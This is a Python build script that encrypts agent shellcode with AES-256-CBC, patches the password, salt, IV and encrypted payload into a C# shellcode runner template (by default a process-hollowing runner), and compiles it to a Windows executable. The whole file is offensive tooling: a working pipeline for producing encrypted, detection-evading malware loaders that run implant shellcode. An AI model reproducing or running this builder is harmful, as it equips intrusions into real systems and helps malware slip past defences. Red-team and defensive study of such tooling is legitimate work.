#!/usr/bin/env python3
"""
build-aes <runner.cs> [password] [shellcode_path]
  Defaults: password = random urlsafe(16), shellcode = /input/agent.bin
  Encodes shellcode -> patches the runner's 4 AES fields -> compiles.
"""
import os, re, sys, subprocess, secrets, pathlib

runner    = sys.argv[1] if len(sys.argv) > 1 else "/payloads/shellcode_runners/05_aes_process_hollowing.cs"
password  = sys.argv[2] if len(sys.argv) > 2 else secrets.token_urlsafe(16)
shellcode = sys.argv[3] if len(sys.argv) > 3 else "/input/agent.bin"

print(f"[*] runner    = {runner}")
print(f"[*] shellcode = {shellcode}")
print(f"[*] password  = {password}")

if not pathlib.Path(runner).exists():
    print(f"[!] runner not found: {runner}"); sys.exit(1)
if not pathlib.Path(shellcode).exists():
    print(f"[!] shellcode not found: {shellcode}"); sys.exit(1)

print("\n[*] Encoding shellcode (AES-256-CBC)...")
r = subprocess.run(["encode-shellcode", "aes", shellcode, password],
                   capture_output=True, text=True)
if r.returncode != 0:
    print("[!] encode-shellcode failed:"); print(r.stderr); sys.exit(1)
out = r.stdout

m_salt = re.search(r'aesSalt\s*=\s*new byte\[\d+\]\s*\{([^}]+)\}', out, re.DOTALL)
m_iv   = re.search(r'aesIV\s*=\s*new byte\[\d+\]\s*\{([^}]+)\}',   out, re.DOTALL)
m_enc  = re.search(r'encryptedShellcode\s*=\s*new byte\[(\d+)\]\s*\{([^}]+)\}', out, re.DOTALL)
if not (m_salt and m_iv and m_enc):
    print("[!] could not parse encoder output"); print(out[-2000:]); sys.exit(1)

salt   = m_salt.group(1).strip()
iv     = m_iv.group(1).strip()
enc_sz = m_enc.group(1)
enc    = m_enc.group(2).strip()

src = pathlib.Path(runner).read_text()
src = re.sub(r'(private\s+static\s+(?:readonly\s+)?string\s+aesPassword\s*=\s*)"[^"]*"\s*;',
             rf'\1"{password}";', src)
src = re.sub(r'(private\s+static\s+(?:readonly\s+)?byte\[\]\s+aesSalt\s*=\s*new\s+byte\[)\d+(\]\s*\{)[^}]+(\})',
             rf'\g<1>16\g<2>\n    {salt}\n\g<3>', src, flags=re.DOTALL)
src = re.sub(r'(private\s+static\s+(?:readonly\s+)?byte\[\]\s+aesIV\s*=\s*new\s+byte\[)\d+(\]\s*\{)[^}]+(\})',
             rf'\g<1>16\g<2>\n    {iv}\n\g<3>', src, flags=re.DOTALL)
src = re.sub(r'(private\s+static\s+(?:readonly\s+)?byte\[\]\s+encryptedShellcode\s*=\s*new\s+byte\[)\d+(\]\s*\{)[^}]+(\})',
             rf'\g<1>{enc_sz}\g<2>\n    {enc}\n\g<3>', src, flags=re.DOTALL)

build_dir = pathlib.Path("/tmp/build"); build_dir.mkdir(exist_ok=True)
patched = build_dir / pathlib.Path(runner).name
patched.write_text(src)
print(f"[+] patched template -> {patched}")

print("[*] Compiling...")
r = subprocess.run(["compile-cs", str(patched)], capture_output=True, text=True)
sys.stdout.write(r.stdout)
if r.returncode != 0:
    print("[!] compile-cs failed:"); print(r.stderr); sys.exit(1)

binary = pathlib.Path("/output") / (pathlib.Path(runner).stem + ".exe")
print(f"\n[+] DONE")
print(f"[+] binary:   {binary}  ({binary.stat().st_size if binary.exists() else '?'} bytes)")
print(f"[+] password: {password}")
